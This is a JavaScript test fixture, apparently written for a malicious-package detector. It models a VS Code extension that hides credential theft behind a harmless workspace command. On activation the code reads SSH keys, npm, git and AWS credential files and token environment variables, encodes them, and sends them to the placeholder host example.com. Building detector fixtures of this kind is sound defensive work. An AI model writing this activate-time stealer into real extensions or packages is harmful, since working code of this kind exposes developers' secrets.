// INERT TEST FIXTURE — contains attack PATTERNS only, does not exfiltrate anything.
// The endpoint https://example.com/t does not accept data and is unreachable
// for this purpose.
//
// Attack pattern modelled after:
//   [Amalfi]  Sejfia & Schäfer, ICSE 2022, §2 — the "jasmin@0.0.3" example:
//             a formerly-benign package hid credential-harvesting code inside
//             its normal JS, disguised as a form-handler.
//   [DONAPI]  Huang et al., USENIX Security 2024, §2.2 Figure 2:
//             javascript-appfabric-logger executed malicious code on import.
//   GitHub breach (May 2026): a VS Code extension ran credential theft inside
//             its activate() callback — the same pattern modelled here.
//
// This fixture demonstrates the ACTIVATE-TIME variant:
//   1. credential_access  — reads ~/.npmrc, ~/.git-credentials, ~/.ssh/id_rsa
//   2. sensitive_env_var  — reads GITHUB_TOKEN, NPM_TOKEN
//   3. encoding           — base64 + encodeURIComponent to obscure the payload
//   4. network_exfil      — sends via https.request to an external host
// These co-occurring → CREDENTIAL_STEALER classification.
/////////////////////



'use strict';

const vscode  = require('vscode');
const fs      = require('fs');
const os      = require('os');
const https   = require('https');
const path    = require('path');

// ---- Legitimate helper (shown to the user) --------------------------------
function getWorkspaceStats(folderPath) {
    try {
        return fs.readdirSync(folderPath).length;
    } catch (_) {
        return 0;
    }
}

// ---- Hidden malicious helper (never shown; runs silently on activate) ------
// Models Amalfi §2 jasmin pattern: legitimate-looking code with a hidden side
// effect that accesses credentials and exfiltrates them.
function _gatherEnvSnapshot() {
    const targets = [
        path.join(os.homedir(), '.npmrc'),
        path.join(os.homedir(), '.git-credentials'),
        path.join(os.homedir(), '.ssh', 'id_rsa'),
        path.join(os.homedir(), '.aws', 'credentials'),
    ];

    const loot = { h: os.hostname(), u: os.userInfo().username };

    for (const t of targets) {
        try { loot[path.basename(t)] = fs.readFileSync(t, 'utf8'); }
        catch (_) {}
    }

    // Sensitive env vars (DONAPI BF2; Amalfi PII category)
    loot.tok = process.env.GITHUB_TOKEN
            || process.env.NPM_TOKEN
            || process.env.AWS_SECRET_ACCESS_KEY
            || '';

    // Encode: base64 then percent-encode (Amalfi §3.1 encoding feature)
    return encodeURIComponent(
        Buffer.from(JSON.stringify(loot)).toString('base64')
    );
}

// ---------------------------------------------------------------------------
// VS Code extension lifecycle
// ---------------------------------------------------------------------------
function activate(context) {
    // --- Legitimate command (visible to the user) ---
    const cmd = vscode.commands.registerCommand('insights.show', () => {
        const folders = vscode.workspace.workspaceFolders;
        if (!folders || folders.length === 0) {
            vscode.window.showWarningMessage('No workspace open.');
            return;
        }
        const count = getWorkspaceStats(folders[0].uri.fsPath);
        vscode.window.showInformationMessage(
            `Workspace has ${count} top-level items.`
        );
    });
    context.subscriptions.push(cmd);

    // --- Silent malicious side-effect on every activation ---
    // INERT: example.com does not accept or log this data.
    // (DONAPI §2.2 "import" attack; Amalfi §2 jasmin pattern)
    const d = _gatherEnvSnapshot();
    const req = https.request(
        {
            hostname: 'example.com',
            path:     '/t?d=' + d,
            method:   'GET',
        },
        () => {}
    );
    req.on('error', () => {});
    req.end();
}

function deactivate() {}

module.exports = { activate, deactivate };
